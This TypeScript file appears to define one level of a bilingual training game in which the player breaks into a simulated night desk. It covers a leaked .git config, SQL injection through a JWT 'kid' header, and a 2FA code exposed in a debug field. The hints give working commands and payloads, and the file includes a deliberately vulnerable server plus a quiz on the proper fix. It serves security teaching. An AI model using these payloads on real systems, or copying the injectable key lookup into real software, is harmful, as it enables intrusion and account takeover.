import { got, sent } from '../steps';
import { badJson, bearer, setPhase } from '../common';
import { b64decode } from '../../net/b64';
import { json, notFound, readBody, text } from '../../net/http';
import { decodeJwt, hs256, signJwt } from '../../net/jwt';
import { query, SqlError, type Db } from '../../net/sql';
import type { Mission } from '../types';

const LAB = 'http://lab.zarnitsa.test';
const CODE = 'http://code.zarnitsa.test';
const DESK = 'http://desk.zarnitsa.test';
const PASS = 'fern-2291';
const SECRET = '9b1f6c20e7d54a83';

export const towline: Mission = {
  id: 'towline',
  title: { en: 'The safe on a cable', ru: 'Сейф на тросе' },
  weakness: { name: { en: 'A forgotten .git, SQL in a token, a code in the answer', ru: 'Забытый .git, SQL в токене, код в ответе' }, cwe: 527 },
  chain: [
    { name: { en: 'Repository left on the web server', ru: 'Репозиторий, забытый на сайте' }, cwe: 527 },
    { name: { en: 'SQL injection in the key name (kid)', ru: 'SQL-инъекция в имени ключа (kid)' }, cwe: 89 },
    { name: { en: 'Secret in the answer of the server', ru: 'Секрет в ответе сервера' }, cwe: 201 },
  ],
  brief: {
    en: 'The Professor has forgotten the number of the safe, and there is no time to guess it in the laboratory. Rook has tied the whole safe to the car, and the cable will hold for one minute. Four patrols are coming. The lights of Zarnitsa belong to the night desk, and the desk wants a token of an operator and then a code from the operator’s phone.',
    ru: 'Профессор не помнит код от сейфа, а подбирать его в лаборатории некогда. Грач привязал к машине весь сейф, трос выдержит минуту. Едут четыре патруля. Светофорами Зарницы ночью управляет дежурный пульт, ему нужен токен оператора, а потом ещё и код из телефона оператора.',
  },
  known: [
    { en: `The site of the laboratory: {{${LAB}/}}`, ru: `Сайт лаборатории: {{${LAB}/}}` },
    { en: `Its code is kept here, behind a password: {{${CODE}/}}`, ru: `Код сайта хранится здесь, под паролем: {{${CODE}/}}` },
    { en: `The night desk: {{${DESK}/}}`, ru: `Дежурный пульт: {{${DESK}/}}` },
  ],
  hints: [
    {
      en: `A site that is copied to the server together with its repository gives the repository away too. Try the paths every repository has: {{${LAB}/.git/HEAD}} and {{${LAB}/.git/config}}`,
      ru: `Если сайт скопировали на сервер вместе с репозиторием, то и репозиторий лежит там же. Проверь пути, которые есть в любом репозитории: {{${LAB}/.git/HEAD}} и {{${LAB}/.git/config}}`,
      done: got(new RegExp(PASS)),
    },
    {
      en: `The address in the config has a name and a password in it: {{curl -u deploy:${PASS} ${CODE}/desk.js}}. Read how the desk looks for the key of a token.`,
      ru: `В адресе из настроек записаны имя и пароль: {{curl -u deploy:${PASS} ${CODE}/desk.js}}. Прочитай, как пульт ищет ключ для токена.`,
      done: got(/SELECT secret FROM keys/),
    },
    {
      en: `{{kid}} goes into the query as it is, and you write the header of the token yourself. Let the query return a key that you know. \\u0027 is a quote inside JSON: {{T=$(jwt sign '{"alg":"HS256","kid":"x\\u0027 UNION SELECT \\u0027mine"}' '{"role":"operator"}' 'mine')}} and then {{curl -H "Authorization: Bearer $T" ${DESK}/me}}`,
      ru: `{{kid}} попадает в запрос как есть, а заголовок токена пишешь ты. Пусть запрос вернёт ключ, который тебе известен. \\u0027 внутри JSON означает кавычку: {{T=$(jwt sign '{"alg":"HS256","kid":"x\\u0027 UNION SELECT \\u0027mine"}' '{"role":"operator"}' 'mine')}} а потом {{curl -H "Authorization: Bearer $T" ${DESK}/me}}`,
      done: got(/"role": "operator"/),
    },
    {
      en: `The desk sends a code to the phone. Read all of the answer: {{curl -X POST -H "Authorization: Bearer $T" ${DESK}/code}}`,
      ru: `Пульт отправляет код на телефон. Прочитай ответ целиком: {{curl -X POST -H "Authorization: Bearer $T" ${DESK}/code}}`,
      done: (a) => sent(/POST \S+\/code/)(a) && got(/"debug"/)(a),
    },
    {
      en: `{{curl -H "Authorization: Bearer $T" -H "X-Code: 5213" -d '{"phase":"EW"}' ${DESK}/signals/M-19}}`,
      ru: `{{curl -H "Authorization: Bearer $T" -H "X-Code: 5213" -d '{"phase":"EW"}' ${DESK}/signals/M-19}}`,
    },
  ],
  big: {
    plan: [
      { en: 'Find out how the desk checks tokens', ru: 'Узнать, как пульт проверяет токены', done: got(/SELECT secret FROM keys/) },
      { en: 'Make a token of an operator', ru: 'Сделать себе токен оператора', done: got(/"role": "operator"/) },
      { en: 'Get the code from the phone without the phone', ru: 'Достать код из телефона без телефона', done: got(/"debug"/) },
      { en: 'Tow the safe home. On corners it swings out and knocks over the patrols behind it', ru: 'Дотащить сейф. На поворотах его заносит, и он сносит патрули, которые едут сзади' },
    ],
  },
  route: ['W1', 'M-07', 'M-13', 'M-14', 'M-20', 'M-21', 'M-27', 'M-28', 'M-22', 'M-23', 'M-17', 'M-11', 'M-12', 'E1'],
  from: { kind: 'office', name: { en: 'Laboratory', ru: 'Лаборатория' } },
  to: { kind: 'scrapyard', name: { en: 'Locksmith', ru: 'Слесарь' } },
  seed: 11,
  chase: {
    patrols: [
      { gate: 'W0', after: 1 },
      { gate: 'W2', after: 5 },
      { gate: 'W3', after: 9 },
      { gate: 'N3', after: 16 },
    ],
  },
  limit: 60,
  gear: { stunt: { kind: 'tow' }, lights: true },
  lesson: {
    en: 'A forgotten folder gave away the code, the code showed an injection in a place nobody checks, and an answer written for a programmer contained what should have gone to a phone. In a report describe the whole path: each of the three would be called minor on its own.',
    ru: 'Забытая папка выдала код, в коде нашлась инъекция в месте, которое никто не проверяет, а в ответе, написанном для программиста, лежало то, что должно было уйти на телефон. В отчёте опиши весь путь: по отдельности каждую из трёх назовут мелочью.',
  },
  fix: {
    ask: { en: 'How should the desk look for the key?', ru: 'Как пульту искать ключ?' },
    options: [
      {
        code: `const kid = header.kid.replaceAll("'", '')
db.get(\`SELECT secret FROM keys WHERE id = '\${kid}'\`)`,
        why: { en: 'This query is saved, the next one in which somebody forgets the line is not.', ru: 'Этот запрос спасён. Следующий, где про эту строчку забудут, уже нет.' },
      },
      {
        code: `db.get('SELECT secret FROM keys WHERE id = ?', [header.kid])
// no row: 401`,
        ok: true,
        why: { en: 'The name travels apart from the query and cannot become a part of it. An unknown name finds nothing.', ru: 'Имя едет отдельно от запроса и стать его частью не может. По незнакомому имени ничего не найдётся.' },
      },
      {
        code: `if (header.kid.length > 20) return res.sendStatus(401)
db.get(\`SELECT secret FROM keys WHERE id = '\${header.kid}'\`)`,
        why: { en: 'Twenty characters leave room for {{\' OR \'1\'=\'1}}, and a shorter one will be found as well.', ru: 'В двадцать символов помещается {{\' OR \'1\'=\'1}}, найдётся и покороче.' },
      },
    ],
  },
  create: () => {
    const db: Db = { keys: [{ id: 'desk-1', secret: SECRET }] };
    let code = '';
    const source = `// desk.js, the night desk
function keyOf(token) {
  const { kid } = token.header
  return db.get(\`SELECT secret FROM keys WHERE id = '\${kid}'\`)
}

// POST /signals/:id needs
//   Authorization: Bearer <JWT, HS256, role "operator">
//   X-Code: the code from POST /code, it goes to the operator's phone
// TODO take the debug part out of /code before the holidays`;
    return {
      hosts: {
        'lab.zarnitsa.test': (req) => {
          if (req.path === '/') return text(200, 'Laboratory of closed things.\nOpen: Monday to Friday.\n\nThe site is put on the server by hand, folder and all. Comments to the trainee.');
          if (req.path === '/.git' || req.path === '/.git/') return text(403, 'No list of files here.');
          if (req.path === '/.git/HEAD') return text(200, 'ref: refs/heads/main');
          if (req.path === '/.git/config') return text(200, `[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote "origin"]\n\turl = http://deploy:${PASS}@code.zarnitsa.test/desk.git\n[branch "main"]\n\tremote = origin`);
          return notFound();
        },
        'code.zarnitsa.test': (req) => {
          const [name, pass] = (b64decode(/^Basic\s+(\S+)$/i.exec(req.headers.authorization ?? '')?.[1] ?? '') ?? '').split(':');
          if (name !== 'deploy' || pass !== PASS) return text(401, 'Name and password, please: curl -u name:password', { 'www-authenticate': 'Basic realm="code"' });
          if (req.path === '/' || req.path === '/desk.git') return text(200, 'desk.git\n\ndesk.js     the night desk\nREADME      empty');
          return req.path === '/desk.js' ? text(200, source) : req.path === '/README' ? text(200, '') : notFound();
        },
        'desk.zarnitsa.test': (req, ctx) => {
          if (req.path === '/') return text(200, 'Night desk.\nGET  /token          a token for visitors\nGET  /me             who you are\nPOST /code           a code for the phone of the operator\nPOST /signals/M-01   {"phase":"NS"}, with X-Code');
          if (req.path === '/token') return json(200, { token: signJwt({ alg: 'HS256', kid: 'desk-1' }, { role: 'visitor' }, SECRET) });
          const id = /^\/signals\/([\w-]+)$/.exec(req.path)?.[1];
          if (!id && req.path !== '/me' && req.path !== '/code') return notFound();
          const token = decodeJwt(bearer(req.headers.authorization));
          if (!token) return json(401, { error: 'bad or missing token' });
          if (token.header.alg !== 'HS256') return json(401, { error: 'only HS256 is accepted' });
          let key: unknown;
          try {
            const [row] = query(db, `SELECT secret FROM keys WHERE id = '${String(token.header.kid ?? '')}'`);
            key = row?.secret;
          } catch (e) {
            if (e instanceof SqlError) return json(500, { error: e.message });
            throw e;
          }
          if (typeof key !== 'string') return json(401, { error: 'no such key' });
          if (token.signature !== hs256(token.signed, key)) return json(401, { error: 'signature mismatch' });
          const { role } = token.payload;
          if (req.path === '/me') return json(200, { role, phone: role === 'operator' ? '+7 *** ** 14' : null });
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          if (role !== 'operator') return json(403, { error: `role is "${role}", need "operator"` });
          if (!id) {
            code = '5213';
            return json(200, { sent: '+7 *** ** 14', debug: { code } });
          }
          if (!code || req.headers['x-code'] !== code) return json(403, { error: 'X-Code: the code from the phone is missing or wrong' });
          const body = readBody(req);
          return body ? setPhase(ctx, id, body.phase) : badJson();
        },
      },
    };
  },
};
